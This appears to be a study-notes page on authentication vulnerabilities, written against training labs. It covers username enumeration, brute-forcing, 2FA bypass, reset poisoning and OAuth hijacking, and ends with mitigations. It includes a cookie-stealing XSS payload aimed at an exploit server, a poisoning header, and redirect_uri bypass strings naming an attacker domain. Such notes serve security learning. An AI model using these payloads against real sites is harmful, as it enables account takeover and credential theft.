[Home](../README.md) / [All topics](README.md) / Access and login

# Authentication vulnerabilities

> **In plain words:** Weak spots in passwords, two-factor codes, password resets and social login.

**On this page:** [What it is](#what-it-is) · [Common causes](#common-causes) · [Example: registering a name that looks the same](#example-registering-a-name-that-looks-the-same) · [Types of authentication](#types-of-authentication) · [Password login](#password-login) · [Multi-factor authentication](#multi-factor-authentication) · [Other login features](#other-login-features) · [OAuth](#oauth) · [Mitigation](#mitigation)

## What it is

Weak login and session handling lets attackers steal passwords, keys or session tokens and act as other users. It was previously called "Broken Authentication".

## Common causes

- Weak password rules
- Insecure password storage
- Poor session management
- No multi-factor authentication
- Credentials placed in URLs
- Weak password recovery

## Example: registering a name that looks the same

1. A user called `darren` already exists, and the site refuses a second `darren`.
2. The attacker registers `   darren`, with three spaces in front, and chooses a password.
3. The site accepts it as a new user.
4. When the attacker logs in with that name, the site removes the spaces and opens the real `darren` account.

**Fix:** clean up the name in the same way at registration and at login, before checking whether it exists.

## Types of authentication

| Factor | Example |
|---|---|
| Something you know | A password or security answer |
| Something you have | A phone or security token |
| Something you are or do | A fingerprint or behaviour pattern |

Problems usually come from:

- **Weak protection** against brute-force attacks.
- **Logic flaws** that let an attacker skip the check, known as broken authentication.

## Password login

### 1. Usernames revealed by different replies

Use Intruder with the username list and compare response lengths. Then test the passwords for the valid name.

### 2. Usernames revealed by small differences

1. In Intruder, use **Grep - Extract** on `Invalid username or password.`
2. Look for a reply with slightly different text.
3. Test the passwords for that username.

### 3. Usernames revealed by response time

*To study.* Reference: [walkthrough by dollarboysushil](https://infosecwriteups.com/authentication-vulnerabilities-lab-5-username-enumeration-via-response-timing-16b07552275a).

### 4. IP block that resets

The counter resets after a successful login.

1. Make a list that switches between your own correct login and one guess for the victim.
2. In the resource pool, set the maximum concurrent requests to 1.
3. Start the attack.

### 5. Usernames revealed by account lock

Only real accounts show "too many attempts".

1. Try each username several times. The longest reply shows the real name.
2. Test the passwords for that name. The reply that looks different is the correct password.

### 6. Several passwords in one request

If the login uses JSON, send a list of passwords:

```json
{
  "username": "carlos",
  "password": ["password1", "password2", "password3"]
}
```

A `302` reply means one of them worked.

### 7. HTTP Basic authentication

The browser sends the username and password in every request, only encoded, not encrypted:

```http
Authorization: Basic base64(username:password)
```

## Multi-factor authentication

### 8. Simple 2FA bypass

The user is already logged in before entering the code. Skip the code page and open the account page directly.

### 9. Broken 2FA logic

1. `GET /login2` sends a code, and `POST /login2` checks it.
2. Change the `verify` parameter to the victim in the `GET` request, so a code is created for them.
3. Change it in the `POST` request too, and brute-force the code.

### 10. Brute-force the 2FA code

*To do with a Burp macro,* which logs in again before each guess.

## Other login features

### 11. "Stay logged in" cookie

The cookie is built like this:

```text
base64(username + ':' + md5(password))
```

1. Log in with **Stay logged in** and decode the cookie.
2. Send a `GET` request for the account page to Intruder and remove the session cookie.
3. Add these payload rules: hash with MD5, add the prefix `carlos:`, then encode with Base64.
4. Run it with the password list.

### 12. Crack a password offline

1. Post a comment that sends the victim's cookie to your exploit server:

```html
<script>document.location='//YOUR-EXPLOIT-SERVER.exploit-server.net/'+document.cookie</script>
```

2. Decode the "stay logged in" cookie from the log.
3. Crack the MD5 hash to get the password.

### 13. Broken password reset

A reset link should contain a token that belongs to one user, expires quickly and works once. In this lab, the server does not check it.

1. Request a reset for your own account and open the link.
2. Submit a new password and intercept the request.
3. Change the username to `carlos`.

### 14. Password reset poisoning

The site builds the reset link from a header.

1. Intercept a reset request and change the username to `carlos`.
2. Add a header with your exploit server:

```http
X-Forwarded-Host: YOUR-EXPLOIT-SERVER.exploit-server.net
```

3. When `carlos` opens the link, the token appears in your log.
4. Use that token to set a new password.

### 15. Guess a password through "change password"

1. Intercept a password change and set the username to `carlos`.
2. Enter two **different** new passwords.
3. Brute-force the current password. "New passwords do not match" shows that it is correct.

## OAuth

OAuth lets a site request limited access to a user's account on another service. The `scope` parameter says what access it wants.

| Step | Authorization code flow | Implicit flow |
|---|---|---|
| 1 | Authorization request | Authorization request |
| 2 | User logs in and agrees | User logs in and agrees |
| 3 | Code is returned | Access token is returned |
| 4 | Site requests a token | API call |
| 5 | Token is returned | Data is returned |
| 6 | API call | |
| 7 | Data is returned | |

### First, look for information

Try these addresses on the authorization server:

```text
/.well-known/oauth-authorization-server
/.well-known/openid-configuration
```

### 16. Implicit flow bypass

The site trusts the user details sent with the token. Change the username and email address in the final request to log in as the victim.

### 17. Forced profile linking

1. Choose to link a social media profile, intercept the linking request, copy its URL and drop it.
2. Put the URL in an iframe on the exploit server and deliver it to the victim.
3. Log in with your social media profile. You enter the victim's account.

### 18. Hijacking through `redirect_uri`

1. Log out and in again, and find the `GET /auth?client_id=...` request.
2. Change `redirect_uri` to your exploit server. The code appears in the log.
3. Put that address in an iframe and deliver it.
4. Use the victim's code to log in.

If the address is checked, try these:

```text
https://default-host.com &@foo.evil-user.net#@bar.evil-user.net/
https://oauth-authorization-server.com/?client_id=123&redirect_uri=client-app.com/callback&redirect_uri=evil-user.net
localhost.evil-user.net
```

### Still to complete

- Stealing OAuth tokens through an open redirect
- Stealing OAuth tokens through a proxy page

## Mitigation

- **Use MFA.** Prefer an authenticator app over SMS.
- **Limit login attempts,** for example a short lockout after 5 failures.
- **Use long passwords.** Allow at least 12 characters and spaces, without forced symbol rules.
- **Protect sessions** with short lifetimes and secure cookie flags.
- **Watch for stolen passwords** by checking services such as Have I Been Pwned.
- **Hash and salt passwords** with bcrypt or Argon2.
- **Disable old login methods,** such as HTTP Basic and FTP logins.
- **Validate and normalize input.**

---

Previous: [Broken access control](03-broken-access-control.md) | Next: [JWT attacks](05-jwt.md)
